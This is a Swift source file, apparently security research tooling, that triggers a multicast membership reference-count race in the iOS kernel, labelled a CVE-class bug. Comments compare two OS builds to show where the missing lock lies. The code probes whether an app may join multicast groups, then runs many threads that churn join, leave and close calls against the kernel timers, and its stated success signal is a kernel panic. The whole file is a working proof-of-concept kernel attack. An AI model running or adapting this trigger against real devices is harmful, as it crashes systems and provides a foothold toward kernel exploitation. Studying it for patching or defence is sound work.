import Darwin
import Foundation

// MARK: - IGMP/MLD multicast membership refcount race (CVE-2026-112474 class)
//
// 24A446 -> 24B119 adds a per-inm lock and a deferred-release queue drain to
// the multicast membership lifetime:
//
//   `_in_joingroup` / `_in6_mc_join` take the inm lock and bump the refcount
//   around the state merge; `_igi_remref` / `_mli_remref` in 24B119 take the
//   same lock, set a deferred flag (byte at inm+0x51 bit 0), move the inm to
//   the relq (`casa` at inm+8), and only later call `_inm_remref` from the
//   drained list.  24A446 lacks that drain: the last reference is dropped
//   without the inm lock while `_igmp_timeout` / `_mld_timeout` walk the same
//   membership lists and free detached records.
//
// App reachability: `setsockopt(IP_ADD_MEMBERSHIP)` / `IPV6_JOIN_GROUP` and
// the implicit leave on `close()` reach `in_joingroup`/`in6_mc_join` and
// `in_leavegroup`/`in6_mc_leave` without special privileges.  iOS normally
// gates multicast behind `com.apple.developer.networking.multicast`; the
// reachability arm reports whether this container is actually allowed to
// join, and if so the churn arm races join/leave/close against the IGMP/MLD
// timers.
//
// The oracle is a kernel panic.  A clean run means the race was not hit, not
// that the window is absent.
enum McastRace {
    private struct V4Iface {
        let name: String
        let index: UInt32
        let addr: in_addr
    }

    private static func strerr(_ e: Int32) -> String {
        guard let p = strerror(e) else { return "errno=\(e)" }
        return "\(String(cString: p))(\(e))"
    }

    private static func ifaceList() -> [V4Iface] {
        var addrs: UnsafeMutablePointer<ifaddrs>?
        guard getifaddrs(&addrs) == 0, let first = addrs else { return [] }
        defer { freeifaddrs(addrs) }
        var out: [V4Iface] = []
        var p: UnsafeMutablePointer<ifaddrs>? = first
        while let cur = p {
            let ifa = cur.pointee
            if let namep = ifa.ifa_name,
               let sap = ifa.ifa_addr,
               sap.pointee.sa_family == sa_family_t(AF_INET),
               if_nametoindex(namep) != 0 {
                let sin = UnsafeRawPointer(sap)
                    .assumingMemoryBound(to: sockaddr_in.self).pointee
                out.append(V4Iface(name: String(cString: namep),
                                   index: if_nametoindex(namep),
                                   addr: sin.sin_addr))
            }
            p = ifa.ifa_next
        }
        return out
    }

    private static func v6Indexes() -> [(String, UInt32)] {
        var seen = Set<String>()
        var out: [(String, UInt32)] = []
        for name in ["lo0", "en0", "pdp_ip0", "awdl0", "llw0", "utun0"] {
            let idx = if_nametoindex(name)
            if idx != 0 && seen.insert(name).inserted { out.append((name, idx)) }
        }
        return out
    }

    /// Join one IPv4 group.  `iface == nil` passes INADDR_ANY so the kernel
    /// picks the interface.
    private static func join4(_ group: String, iface: in_addr?) -> Int32 {
        let fd = socket(AF_INET, SOCK_DGRAM, 0)
        if fd < 0 { return errno }
        defer { close(fd) }
        var g = in_addr()
        guard inet_pton(AF_INET, group, &g) == 1 else { return EINVAL }
        var mreq = ip_mreq()
        mreq.imr_multiaddr = g
        mreq.imr_interface = iface ?? in_addr(s_addr: 0)
        let r = setsockopt(fd, IPPROTO_IP, IP_ADD_MEMBERSHIP, &mreq,
                           socklen_t(MemoryLayout<ip_mreq>.size))
        return r == 0 ? 0 : errno
    }

    private static func join6(_ group: String, index: UInt32) -> Int32 {
        let fd = socket(AF_INET6, SOCK_DGRAM, 0)
        if fd < 0 { return errno }
        defer { close(fd) }
        var g = in6_addr()
        guard inet_pton(AF_INET6, group, &g) == 1 else { return EINVAL }
        var mreq = ipv6_mreq()
        mreq.ipv6mr_multiaddr = g
        mreq.ipv6mr_interface = index
        let r = setsockopt(fd, IPPROTO_IPV6, IPV6_JOIN_GROUP, &mreq,
                           socklen_t(MemoryLayout<ipv6_mreq>.size))
        return r == 0 ? 0 : errno
    }

    /// One-shot reachability: can this container join a group at all, and on
    /// which interfaces?  Runs one join/leave per case.
    static func reach() -> [String] {
        var lines = [
            "mcjoin — IGMP/MLD membership reachability",
            "  uid=\(getuid()) pid=\(getpid())",
        ]
        let ifs = ifaceList()
        lines.append("  v4 ifaces=\(ifs.map { "\($0.name)#\($0.index)" })")
        lines.append("  v6 ifaces=\(v6Indexes().map { "\($0.0)#\($0.1)" })")

        let anyErr = join4("239.255.255.250", iface: nil)
        lines.append("  join4 239.255.255.250 any → \(anyErr == 0 ? "OK" : strerr(anyErr))")
        for i in ifs {
            let e = join4("239.255.43.21", iface: i.addr)
            lines.append("  join4 239.255.43.21 @\(i.name) → \(e == 0 ? "OK" : strerr(e))")
        }
        for (name, idx) in v6Indexes() {
            let e = join6("ff02::1", index: idx)
            lines.append("  join6 ff02::1 @\(name)#\(idx) → \(e == 0 ? "OK" : strerr(e))")
        }
        // Multicast send-side check: IP_MULTICAST_IF + send to 224.0.0.1.
        let fd = socket(AF_INET, SOCK_DGRAM, 0)
        if fd >= 0 {
            var one: Int32 = 1
            let loopRc = setsockopt(fd, IPPROTO_IP, IP_MULTICAST_LOOP, &one, 4)
            var dst = sockaddr_in()
            dst.sin_len = UInt8(MemoryLayout<sockaddr_in>.size)
            dst.sin_family = sa_family_t(AF_INET)
            dst.sin_port = UInt16(9).bigEndian
            inet_pton(AF_INET, "224.0.0.1", &dst.sin_addr)
            var sent: Int = -1
            withUnsafePointer(to: &dst) { sp in
                sp.withMemoryRebound(to: sockaddr.self, capacity: 1) { sa in
                    sent = sendto(fd, "x", 1, 0, sa, socklen_t(MemoryLayout<sockaddr_in>.size))
                }
            }
            lines.append("  multicast_loop=\(loopRc == 0 ? "OK" : strerr(errno))"
                + " sendto 224.0.0.1:9=\(sent == 1 ? "OK" : strerr(errno))")
            close(fd)
        } else {
            lines.append("  multicast socket → \(strerr(errno))")
        }
        return lines
    }

    // MARK: - churn

    private final class Ctx {
        let lock = NSLock()
        var stop = false
        var socks: UInt64 = 0
        var joinsOK: UInt64 = 0
        var dropsOK: UInt64 = 0
        var closes: UInt64 = 0
        var joinErr: [Int32: Int] = [:]
        var dropErr: [Int32: Int] = [:]
        var socketErr: [Int32: Int] = [:]
        var byMode: [String: UInt64] = [:]

        func stopped() -> Bool {
            lock.lock(); defer { lock.unlock() }; return stop
        }
        func bump(_ k: String, _ n: UInt64 = 1) {
            lock.lock(); byMode[k, default: 0] += n; lock.unlock()
        }
        func joinOK() { lock.lock(); joinsOK += 1; lock.unlock() }
        func dropOK() { lock.lock(); dropsOK += 1; lock.unlock() }
        func joinFail(_ e: Int32) { lock.lock(); joinErr[e, default: 0] += 1; lock.unlock() }
        func dropFail(_ e: Int32) { lock.lock(); dropErr[e, default: 0] += 1; lock.unlock() }
        func sockFail(_ e: Int32) { lock.lock(); socketErr[e, default: 0] += 1; lock.unlock() }
        func sockOK() { lock.lock(); socks += 1; lock.unlock() }
        func closeOK() { lock.lock(); closes += 1; lock.unlock() }
    }

    /// Groups chosen so every thread collides on the same small set, which is
    /// what pushes the last-reference path through `inm_remref`/`in6m_remref`.
    private static let v4Groups = ["239.255.11.1", "239.255.11.2",
                                   "239.255.11.3", "239.255.11.4"]
    private static let v6Groups = ["ff3e::11:1", "ff3e::11:2",
                                   "ff3e::11:3", "ff3e::11:4"]

    private static func churnOnce(_ ctx: Ctx, mode: String, ifs: [V4Iface],
                                  idx: [(String, UInt32)]) {
        let use6 = Bool.random()
        let fd = socket(use6 ? AF_INET6 : AF_INET, SOCK_DGRAM, 0)
        if fd < 0 { ctx.sockFail(errno); return }
        ctx.sockOK()

        if use6 {
            guard let (_, id) = idx.randomElement() else { close(fd); return }
            let group = v6Groups.randomElement()!
            var g = in6_addr()
            _ = inet_pton(AF_INET6, group, &g)
            var mreq = ipv6_mreq()
            mreq.ipv6mr_multiaddr = g
            mreq.ipv6mr_interface = id
            let r = setsockopt(fd, IPPROTO_IPV6, IPV6_JOIN_GROUP, &mreq,
                               socklen_t(MemoryLayout<ipv6_mreq>.size))
            if r == 0 { ctx.joinOK() } else { ctx.joinFail(errno) }
            if mode != "fast" && r == 0 {
                let d = setsockopt(fd, IPPROTO_IPV6, IPV6_LEAVE_GROUP, &mreq,
                                   socklen_t(MemoryLayout<ipv6_mreq>.size))
                if d == 0 { ctx.dropOK() } else { ctx.dropFail(errno) }
            }
        } else {
            let group = v4Groups.randomElement()!
            var g = in_addr()
            _ = inet_pton(AF_INET, group, &g)
            var mreq = ip_mreq()
            mreq.imr_multiaddr = g
            // Alternate between ANY and a concrete interface address so both
            // the ifp-selected and the bound-join paths are exercised.
            if let i = ifs.randomElement(), Bool.random() {
                mreq.imr_interface = i.addr
            } else {
                mreq.imr_interface = in_addr(s_addr: 0)
            }
            let r = setsockopt(fd, IPPROTO_IP, IP_ADD_MEMBERSHIP, &mreq,
                               socklen_t(MemoryLayout<ip_mreq>.size))
            if r == 0 { ctx.joinOK() } else { ctx.joinFail(errno) }
            if mode != "fast" && r == 0 {
                let d = setsockopt(fd, IPPROTO_IP, IP_DROP_MEMBERSHIP, &mreq,
                                   socklen_t(MemoryLayout<ip_mreq>.size))
                if d == 0 { ctx.dropOK() } else { ctx.dropFail(errno) }
            }
        }
        close(fd)
        ctx.closeOK()
        ctx.bump(mode)
    }

    static func run(seconds: Int, threads: Int, mode: String) -> [String] {
        let ifs = ifaceList()
        let idx = v6Indexes()
        let nthreads = min(max(threads, 1), 16)
        let secs = min(max(seconds, 1), 600)
        let ctx = Ctx()
        let deadline = DispatchTime.now() + .seconds(secs)
        let modeName = ["fast", "leave", "mix"].contains(mode) ? mode : "mix"

        var lines = [
            "mcrace — IGMP/MLD join/leave/close churn (CVE-2026-112474 class)",
            "  A 24A446 last inm_remref without the inm lock / relq drain",
            "  B 24B119 per-inm lock + deferred relq drain in igi_remref/mli_remref",
            "  oracle: panic; a clean run means NOT hit",
            "  mode=\(modeName) seconds=\(secs) threads=\(nthreads)",
            "  v4 ifaces=\(ifs.map { "\($0.name)#\($0.index)" }) v6=\(idx.map { "\($0.0)#\($0.1)" })",
        ]

        // Reachability first: if joins are denied, the churn below is a no-op.
        let probe = join4("239.255.255.250", iface: nil)
        lines.append("  probe join4 any → \(probe == 0 ? "OK" : strerr(probe))")
        if probe != 0 {
            lines.append("  verdict: membership join denied in this container;"
                + " no reachable churn arm (uid=\(getuid()))")
            return lines
        }

        let group = DispatchGroup()
        for _ in 0..<nthreads {
            group.enter()
            DispatchQueue.global(qos: .userInitiated).async {
                defer { group.leave() }
                while !ctx.stopped() && DispatchTime.now() < deadline {
                    let m: String
                    switch modeName {
                    case "fast": m = "fast"
                    case "leave": m = "leave"
                    default: m = Bool.random() ? "fast" : "leave"
                    }
                    churnOnce(ctx, mode: m, ifs: ifs, idx: idx)
                    // A tight socket()+close() loop can starve the timer
                    // thread; yield every so often so the IGMP/MLD timeout
                    // actually runs against the memberships we are tearing
                    // down.
                    if Int.random(in: 0..<8) == 0 { usleep(50) }
                }
            }
        }
        while DispatchTime.now() < deadline { usleep(20_000) }
        ctx.lock.lock(); ctx.stop = true; ctx.lock.unlock()
        group.wait()
        ctx.lock.lock()
        let st = (socks: ctx.socks, joins: ctx.joinsOK, drops: ctx.dropsOK,
                  closes: ctx.closes, joinErr: ctx.joinErr,
                  dropErr: ctx.dropErr, socketErr: ctx.socketErr,
                  byMode: ctx.byMode)
        ctx.lock.unlock()

        lines.append("  sockets=\(st.socks) closes=\(st.closes)"
            + " joins_ok=\(st.joins) drops_ok=\(st.drops)")
        lines.append("  join_err=\(st.joinErr) drop_err=\(st.dropErr)"
            + " socket_err=\(st.socketErr)")
        lines.append("  by_mode=\(st.byMode)")
        lines.append("  uid=\(getuid()) survived=yes")
        return lines
    }
}
